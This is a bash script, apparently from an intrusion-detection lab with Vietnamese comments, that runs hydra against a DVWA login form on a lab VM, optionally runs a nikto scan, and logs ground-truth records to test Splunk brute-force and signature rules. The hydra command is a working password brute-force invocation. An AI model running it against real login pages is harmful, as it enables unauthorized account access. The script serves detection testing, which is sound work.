#!/usr/bin/env bash
# Attack script: Basic - HTTP Brute Force. Tool that: hydra (POST /dvwa/login.php).
# Trigger: detections/basic-attack-rules/http-brute-force.spl (POST toi URI co "login").
# Tuy chon --with-sig: chay nikto (tool that) de sinh payload khai thac cho Signature rule.
#
# Luu y: DVWA dung CSRF user_token xoay vong moi request, nen hydra KHONG xac nhan duoc
# mat khau dung; muc dich o day la SINH luu luong brute force that de IDS phat hien,
# khong phai de dang nhap thanh cong.
#
# Usage:
#   bash attacks/basic/run_http_bruteforce.sh [--target IP] [--user NAME] \
#       [--passwords PATH] [--with-sig] [--gt-file PATH]
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(cd "$SCRIPT_DIR/../.." && pwd)"
# shellcheck source=../../lab/common.sh
source "$REPO_ROOT/lab/common.sh"
load_env

TARGET="$VM3_IP"
USER_NAME="admin"
PASSWORDS="$REPO_ROOT/attacks/wordlists/passwords.txt"
WITH_SIG=0
GT_FILE="${GROUND_TRUTH_LOG:-/tmp/idps_ground_truth.jsonl}"

while [[ $# -gt 0 ]]; do
  case "$1" in
    --target) TARGET="${2:-$VM3_IP}"; shift 2 ;;
    --user) USER_NAME="${2:-admin}"; shift 2 ;;
    --passwords) PASSWORDS="${2:-$PASSWORDS}"; shift 2 ;;
    --with-sig) WITH_SIG=1; shift ;;
    --gt-file) GT_FILE="${2:-$GT_FILE}"; shift 2 ;;
    -h|--help) echo "Usage: $0 [--target IP] [--user NAME] [--passwords PATH] [--with-sig] [--gt-file PATH]"; exit 0 ;;
    *) die "Unknown argument: $1" ;;
  esac
done

require_tool hydra "apt install hydra"
[[ -s "$PASSWORDS" ]] || die "Thieu wordlist pass: $PASSWORDS"
n_attempts="$(grep -cve '^[[:space:]]*$' "$PASSWORDS")"

EPISODE_ID="ep-basic-httpbrute-$(date -u +%Y%m%dT%H%M%SZ)-$$"
START_TIME="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
log "[Basic HTTP Brute Force] episode=$EPISODE_ID src=$VM1_IP target=$TARGET user=$USER_NAME attempts=$n_attempts (hydra)"

# DVWA login.php: field username/password/Login; that bai hien "Login failed".
hydra -l "$USER_NAME" -P "$PASSWORDS" -I -f -o /dev/stdout \
  "$TARGET" http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" || true

if [[ "$WITH_SIG" -eq 1 ]]; then
  require_tool nikto "apt install nikto"
  log "[Basic + Sig] nikto quet $TARGET de sinh payload khai thac (Signature rule)"
  nikto -h "http://${TARGET}/dvwa/" -maxtime 60 || true
fi

END_TIME="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
printf '{"episode_id":"%s","uc":"basic","start_time":"%s","end_time":"%s","src_host":"%s","dest_host":"%s","action":"http_brute_force_%s_attempts_hydra"}\n' \
  "$EPISODE_ID" "$START_TIME" "$END_TIME" "$VM1_IP" "$TARGET" "$n_attempts" >> "$GT_FILE"
log "[Basic HTTP Brute Force] done; ground_truth appended to $GT_FILE"
